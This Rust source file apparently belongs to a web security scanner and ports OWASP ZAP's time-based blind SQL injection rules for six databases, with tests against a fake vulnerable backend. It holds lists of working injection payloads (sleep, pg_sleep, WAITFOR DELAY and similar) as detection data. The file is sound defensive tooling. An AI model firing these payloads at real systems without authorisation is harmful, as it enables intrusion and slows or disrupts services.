//! Time-based (blind) SQL injection, one rule per RDBMS.
//!
//! Ported from OWASP ZAP's `SqlInjectionMySqlTimingScanRule` (40019),
//! `SqlInjectionHypersonicTimingScanRule` (40020),
//! `SqlInjectionOracleTimingScanRule` (40021),
//! `SqlInjectionPostgreSqlTimingScanRule` (40022),
//! `SqlInjectionSqLiteTimingScanRule` (40024) and
//! `SqlInjectionMsSqlTimingScanRule` (40027) (zap-extensions `ascanrules`,
//! Apache-2.0), by way of brainproxy's
//! `scan/active/rules/injection/sql_injection_*_timing.rs` (Apache-2.0).
//!
//! Each rule injects a payload that asks the database to pause and confirms,
//! with [`confirm_delay`], that the slow request is
//! reliably slower than a control by about the requested delay. Because they
//! make the server wait, these rules are `intrusive` and off by default.

use oxytalon_model::{Confidence, Severity};

use super::super::common::{by_strength, confirm_delay, point};
use crate::probe::BoxFuture;
use crate::rule::{ActiveRule, AlertDef, Category, Cx, RuleScope};
use crate::verify::{Proof, ProofKind};

const DESC: &str = "SQL injection may be possible.";
const SOLN: &str = "Do not trust client side input, even if there is client side validation in place.\n\
    In general, type check all data on the server side.\n\
    If the application uses JDBC, use PreparedStatement or CallableStatement, with parameters passed by '?'\n\
    If the application uses ASP, use ADO Command Objects with strong type checking and parameterized queries.\n\
    If database Stored Procedures can be used, use them.\n\
    Do *not* concatenate strings into queries in the stored procedure, or use 'exec', 'exec immediate', or \
    equivalent functionality!\n\
    Do not create dynamic SQL queries using simple string concatenation.\n\
    Escape all data received from the client.\n\
    Apply an 'allow list' of allowed characters, or a 'deny list' of disallowed characters in user input.\n\
    Apply the principle of least privilege by using the least privileged database user possible.";
const REFS: &[&str] =
    &["https://cheatsheetseries.owasp.org/cheatsheets/SQL_Injection_Prevention_Cheat_Sheet.html"];

const VALUE: &str = "<<<<ORIGINALVALUE>>>>";
const SLEEP: &str = "{delay}";

/// A template as the proof holds it: the original value filled in, and the
/// delay as the database reads it ([`delayed`](crate::verify::proof::delayed)
/// fills that).
fn assemble(template: &str, value: &str, delay: &str) -> String {
    template.replace(SLEEP, delay).replace(VALUE, value)
}

fn other_info(attack: &str, slow_ms: u128, value: &str, base_ms: u128) -> String {
    use super::super::common::grouped;
    format!(
        "The query time is controllable using parameter value [{attack}], which caused the request to take \
         [{}] milliseconds, when the original unmodified query with value [{value}] took [{}] milliseconds.",
        grouped(slow_ms as i64),
        grouped(base_ms as i64)
    )
}

/// One time-based SQL injection rule.
struct Spec {
    id: &'static str,
    plugin: u32,
    alert: &'static AlertDef,
    templates: &'static [&'static str],
    /// Templates tried at LOW, MEDIUM, HIGH, INSANE.
    limits: [usize; 4],
    /// How the database writes a delay (see
    /// [`delayed`](crate::verify::proof::delayed)).
    delay: &'static str,
}

async fn scan(cx: &Cx<'_>, spec: &Spec) {
    let (param, value) = point(cx);
    let max = by_strength(cx.strength(), spec.limits);
    for template in spec.templates.iter().take(max) {
        if cx.stopped() {
            return;
        }
        let template = assemble(template, &value, spec.delay);
        if let Some((payload, resp)) = confirm_delay(cx, &template).await {
            let info = other_info(
                &payload,
                resp.duration.as_millis(),
                &value,
                cx.base_response().duration.as_millis(),
            );
            let finding = spec
                .alert
                .raise(Some(param.clone()), "")
                .payload(payload)
                .other_info(info)
                .proof(Proof::new(ProofKind::Timing { template }));
            cx.report(finding, &resp);
            return;
        }
    }
}

macro_rules! sql_timing_rule {
    ($rule:ident, $spec:ident, $alert:ident, $id:literal, $plugin:literal, $name:literal,
     $templates:ident, $limits:expr, $delay:expr) => {
        static $alert: AlertDef = AlertDef {
            alert_ref: stringify!($plugin),
            name: $name,
            severity: Severity::High,
            confidence: Confidence::Medium,
            cwe: 89,
            wasc: 19,
            description: DESC,
            solution: SOLN,
            references: REFS,
        };
        static $spec: Spec = Spec {
            id: $id,
            plugin: $plugin,
            alert: &$alert,
            templates: &$templates,
            limits: $limits,
            delay: $delay,
        };
        pub struct $rule;
        impl ActiveRule for $rule {
            fn id(&self) -> &'static str {
                $spec.id
            }
            fn name(&self) -> &'static str {
                $name
            }
            fn zap_plugin_id(&self) -> u32 {
                $spec.plugin
            }
            fn cwe(&self) -> u32 {
                89
            }
            fn wasc(&self) -> u32 {
                19
            }
            fn category(&self) -> Category {
                Category::Injection
            }
            fn alerts(&self) -> &'static [&'static AlertDef] {
                static ALERTS: [&AlertDef; 1] = [&$alert];
                &ALERTS
            }
            fn scope(&self) -> RuleScope {
                RuleScope::Param
            }
            fn intrusive(&self) -> bool {
                true
            }
            fn scan<'a>(&'a self, cx: &'a Cx<'a>) -> BoxFuture<'a, ()> {
                Box::pin(scan(cx, &$spec))
            }
        }
    };
}

// MySQL >= 5.0.12 sleep(); ZAP SqlInjectionMySqlTimingScanRule.
const MYSQL: [&str; 21] = [
    "<<<<ORIGINALVALUE>>>> / sleep({delay}) ",
    "<<<<ORIGINALVALUE>>>>' / sleep({delay}) / '",
    "<<<<ORIGINALVALUE>>>>\" / sleep({delay}) / \"",
    "<<<<ORIGINALVALUE>>>> and 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>' and 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" and 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>> where 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>' where 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" where 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>> or 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>' or 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" or 0 in (select sleep({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>> where 0 in (select sleep({delay}) ) ",
    "<<<<ORIGINALVALUE>>>>' where 0 in (select sleep({delay}) ) and ''='",
    "<<<<ORIGINALVALUE>>>>\" where 0 in (select sleep({delay}) ) and \"\"=\"",
    "<<<<ORIGINALVALUE>>>> and 0 in (select sleep({delay}) ) ",
    "<<<<ORIGINALVALUE>>>>' and 0 in (select sleep({delay}) ) and ''='",
    "<<<<ORIGINALVALUE>>>>\" and 0 in (select sleep({delay}) ) and \"\"=\"",
    "<<<<ORIGINALVALUE>>>> or 0 in (select sleep({delay}) ) ",
    "<<<<ORIGINALVALUE>>>>' or 0 in (select sleep({delay}) ) and ''='",
    "<<<<ORIGINALVALUE>>>>\" or 0 in (select sleep({delay}) ) and \"\"=\"",
];
/// Whole seconds.
const SECS: &str = "{delay}";
sql_timing_rule!(
    SqlInjectionMySqlTiming,
    MYSQL_SPEC,
    MYSQL_ALERT,
    "active/sqli-mysql-timing",
    40019,
    "SQL Injection - MySQL (Time Based)",
    MYSQL,
    [6, 10, 12, 21],
    SECS
);

// PostgreSQL pg_sleep(); ZAP SqlInjectionPostgreSqlTimingScanRule.
const POSTGRES: [&str; 15] = [
    "case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end -- ",
    "'case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end -- ",
    "\"case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end -- ",
    "<<<<ORIGINALVALUE>>>> / case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ",
    "<<<<ORIGINALVALUE>>>>' / case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end / '",
    "<<<<ORIGINALVALUE>>>>\" / case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end / \"",
    "<<<<ORIGINALVALUE>>>> where 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>' where 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>\" where 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>> and 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>' and 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>\" and 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>> or 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>' or 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
    "<<<<ORIGINALVALUE>>>>\" or 0 in (select case when cast(pg_sleep({delay}) as varchar) > '' then 0 else 1 end ) -- ",
];
sql_timing_rule!(
    SqlInjectionPostgreSqlTiming,
    POSTGRES_SPEC,
    POSTGRES_ALERT,
    "active/sqli-postgresql-timing",
    40022,
    "SQL Injection - PostgreSQL (Time Based)",
    POSTGRES,
    [3, 5, 10, 15],
    SECS
);

// Oracle DBMS_SESSION.SLEEP(); ZAP SqlInjectionOracleTimingScanRule.
const ORACLE: [&str; 12] = [
    "(DBMS_SESSION.SLEEP({delay}))",
    "<<<<ORIGINALVALUE>>>> / (DBMS_SESSION.SLEEP({delay})) ",
    "<<<<ORIGINALVALUE>>>>' / (DBMS_SESSION.SLEEP({delay})) / '",
    "<<<<ORIGINALVALUE>>>>\" / (DBMS_SESSION.SLEEP({delay})) / \"",
    "<<<<ORIGINALVALUE>>>> and exists (DBMS_SESSION.SLEEP({delay})) -- ",
    "<<<<ORIGINALVALUE>>>>' and exists (DBMS_SESSION.SLEEP({delay})) -- ",
    "<<<<ORIGINALVALUE>>>>\" and exists (DBMS_SESSION.SLEEP({delay})) -- ",
    "<<<<ORIGINALVALUE>>>>) and exists (DBMS_SESSION.SLEEP({delay})) -- ",
    "<<<<ORIGINALVALUE>>>> or exists (DBMS_SESSION.SLEEP({delay})) -- ",
    "<<<<ORIGINALVALUE>>>>' or exists (DBMS_SESSION.SLEEP({delay})) -- ",
    "<<<<ORIGINALVALUE>>>>\" or exists (DBMS_SESSION.SLEEP({delay})) -- ",
    "<<<<ORIGINALVALUE>>>>) or exists (DBMS_SESSION.SLEEP({delay})) -- ",
];
sql_timing_rule!(
    SqlInjectionOracleTiming,
    ORACLE_SPEC,
    ORACLE_ALERT,
    "active/sqli-oracle-timing",
    40021,
    "SQL Injection - Oracle (Time Based)",
    ORACLE,
    [3, 5, 10, 12],
    SECS
);

// MSSQL WAITFOR DELAY 'hh:mm:ss'; ZAP SqlInjectionMsSqlTimingScanRule.
const MSSQL: [&str; 15] = [
    "<<<<ORIGINALVALUE>>>> WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>' WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>\" WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>) WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>) ' WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>) \" WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>)) WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>)) ' WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>)) \" WAITFOR DELAY '{delay}' -- ",
    "<<<<ORIGINALVALUE>>>>) WAITFOR DELAY '{delay}' (",
    "<<<<ORIGINALVALUE>>>>) ' WAITFOR DELAY '{delay}' (",
    "<<<<ORIGINALVALUE>>>>) \" WAITFOR DELAY '{delay}' (",
    "<<<<ORIGINALVALUE>>>>)) WAITFOR DELAY '{delay}' ((",
    "<<<<ORIGINALVALUE>>>>)) ' WAITFOR DELAY '{delay}' ((",
    "<<<<ORIGINALVALUE>>>>)) \" WAITFOR DELAY '{delay}' ((",
];
sql_timing_rule!(
    SqlInjectionMsSqlTiming,
    MSSQL_SPEC,
    MSSQL_ALERT,
    "active/sqli-mssql-timing",
    40027,
    "SQL Injection - MsSQL (Time Based)",
    MSSQL,
    [6, 10, 12, 15],
    "{delay:hms}"
);

// Hypersonic (HSQLDB) java.lang.Thread.sleep(ms); ZAP SqlInjectionHypersonicTimingScanRule.
const HYPERSONIC: [&str; 15] = [
    "; select \"java.lang.Thread.sleep\"({delay}) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "'; select \"java.lang.Thread.sleep\"({delay}) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "\"; select \"java.lang.Thread.sleep\"({delay}) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "); select \"java.lang.Thread.sleep\"({delay}) from INFORMATION_SCHEMA.SYSTEM_COLUMNS where TABLE_NAME = 'SYSTEM_COLUMNS' and COLUMN_NAME = 'TABLE_NAME' -- ",
    "<<<<ORIGINALVALUE>>>> / \"java.lang.Thread.sleep\"({delay}) ",
    "<<<<ORIGINALVALUE>>>>' / \"java.lang.Thread.sleep\"({delay}) / '",
    "<<<<ORIGINALVALUE>>>>\" / \"java.lang.Thread.sleep\"({delay}) / \"",
    "<<<<ORIGINALVALUE>>>> and exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>' and exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" and exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>) and exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>> or exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>' or exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>\" or exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
    "<<<<ORIGINALVALUE>>>>) or exists ( select \"java.lang.Thread.sleep\"({delay}) ) -- ",
];
sql_timing_rule!(
    SqlInjectionHypersonicTiming,
    HYPERSONIC_SPEC,
    HYPERSONIC_ALERT,
    "active/sqli-hypersonic-timing",
    40020,
    "SQL Injection - Hypersonic SQL (Time Based)",
    HYPERSONIC,
    [6, 10, 12, 15],
    "{delay*1000}"
);

// SQLite has no sleep(): a recursive CTE of N rows is the work. ZAP
// SqlInjectionSqLiteTimingScanRule. The {delay} token is scaled to
// a row count chosen to take at least that many seconds.
const SQLITE_ROWS: &str = "{delay*2000000}";
const SQLITE: [&str; 6] = [
    "case (with recursive bp(i) as (select 1 union all select i+1 from bp limit {delay}) select count(*) from bp) when 0 then 1 else 1 end ",
    "<<<<ORIGINALVALUE>>>> * case (with recursive bp(i) as (select 1 union all select i+1 from bp limit {delay}) select count(*) from bp) when 0 then 1 else 1 end ",
    "<<<<ORIGINALVALUE>>>>' | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit {delay}) select count(*) from bp) when 0 then \"\" else \"\" end | '",
    "<<<<ORIGINALVALUE>>>>\" | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit {delay}) select count(*) from bp) when 0 then \"\" else \"\" end | \"",
    "<<<<ORIGINALVALUE>>>>' | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit {delay}) select count(*) from bp) when 0 then \"\" else \"\" end --",
    "<<<<ORIGINALVALUE>>>>\" | case (with recursive bp(i) as (select 1 union all select i+1 from bp limit {delay}) select count(*) from bp) when 0 then \"\" else \"\" end --",
];
sql_timing_rule!(
    SqlInjectionSqLiteTiming,
    SQLITE_SPEC,
    SQLITE_ALERT,
    "active/sqli-sqlite-timing",
    40024,
    "SQL Injection - SQLite (Time Based)",
    SQLITE,
    [1, 3, 6, 6],
    SQLITE_ROWS
);

#[cfg(test)]
mod tests {
    use crate::probe::Response;
    use std::time::Duration;

    use super::super::super::common::delay_proof_fits;
    use super::*;
    use crate::points::{PointKind, PointOptions, points};
    use crate::policy::{Strength, Threshold};
    use crate::probe::FakeProbe;
    use crate::raw::target;
    use crate::verify::proof::delayed;

    fn resp(secs: u64) -> Response {
        let mut r = Response::new(
            200,
            vec![("Content-Type".into(), "text/html".into())],
            b"ok".to_vec(),
        );
        r.duration = Duration::from_millis(secs * 1000 + 50);
        r
    }

    /// A fake vulnerable DB: the query value is injected into a SQL statement;
    /// `detect` pulls the requested pause (whole seconds) out of the payload.
    async fn scan_rule(
        rule: &dyn ActiveRule,
        detect: impl Fn(&str) -> u64 + Send + Sync + 'static,
    ) -> (usize, usize) {
        let raw = b"GET /s?id=7 HTTP/1.1\r\nHost: h\r\n\r\n".to_vec();
        let pts = points(&raw, &PointOptions::default());
        let point = pts
            .into_iter()
            .find(|p| p.kind == PointKind::Query)
            .unwrap();
        let probe = FakeProbe::new(move |raw| {
            let t = target(raw);
            let v = t.split("id=").nth(1).unwrap_or("");
            let decoded = crate::encode::url_decode(v);
            Ok(resp(detect(&decoded)))
        });
        let base = {
            let mut r = Response::new(
                200,
                vec![("Content-Type".into(), "text/html".into())],
                b"ok".to_vec(),
            );
            r.duration = Duration::from_millis(40);
            r
        };
        let cx = Cx::new(
            &probe,
            raw,
            base,
            Some(point),
            Strength::Low,
            Threshold::Low,
        );
        rule.scan(&cx).await;
        let found = cx.take_findings();
        assert!(found.iter().all(delay_proof_fits));
        (found.len(), probe.count())
    }

    #[tokio::test]
    async fn mysql_sleep_is_found() {
        // Vulnerable: sleep(N) actually pauses N seconds.
        let (n, _) = scan_rule(&SqlInjectionMySqlTiming, |p| {
            p.find("sleep(")
                .and_then(|i| p[i + 6..].split(')').next())
                .and_then(|s| s.trim().parse::<u64>().ok())
                .unwrap_or(0)
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn mysql_safe_is_quiet() {
        let (n, _) = scan_rule(&SqlInjectionMySqlTiming, |_| 0).await;
        assert_eq!(n, 0);
    }

    #[tokio::test]
    async fn mssql_waitfor_is_found() {
        let (n, _) = scan_rule(&SqlInjectionMsSqlTiming, |p| {
            // WAITFOR DELAY 'h:m:s'
            p.split("WAITFOR DELAY '")
                .nth(1)
                .and_then(|s| s.split('\'').next())
                .and_then(|hms| {
                    let parts: Vec<u64> = hms.split(':').filter_map(|x| x.parse().ok()).collect();
                    (parts.len() == 3).then(|| parts[0] * 3600 + parts[1] * 60 + parts[2])
                })
                .unwrap_or(0)
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn sqlite_rows_is_found() {
        let (n, _) = scan_rule(&SqlInjectionSqLiteTiming, |p| {
            p.split("limit ")
                .nth(1)
                .and_then(|s| s.split(')').next())
                .and_then(|s| s.trim().parse::<u64>().ok())
                .map(|rows| rows / 2_000_000)
                .unwrap_or(0)
        })
        .await;
        assert_eq!(n, 1);
    }

    #[tokio::test]
    async fn all_variants_quiet_on_safe_app() {
        for rule in [
            &SqlInjectionMySqlTiming as &dyn ActiveRule,
            &SqlInjectionPostgreSqlTiming,
            &SqlInjectionOracleTiming,
            &SqlInjectionMsSqlTiming,
            &SqlInjectionHypersonicTiming,
            &SqlInjectionSqLiteTiming,
        ] {
            let (n, _) = scan_rule(rule, |_| 0).await;
            assert_eq!(n, 0, "{}", rule.id());
        }
    }

    #[test]
    fn assembles_payloads() {
        let mysql = assemble(MYSQL[1], "test", SECS);
        assert_eq!(delayed(&mysql, 5), "test' / sleep(5) / '");
        let mssql = assemble(MSSQL[0], "test", MSSQL_SPEC.delay);
        assert!(delayed(&mssql, 5).contains("'0:0:5'"));
        let hsql = assemble(HYPERSONIC[4], "1", HYPERSONIC_SPEC.delay);
        assert!(delayed(&hsql, 5).contains("(5000)"));
    }
}
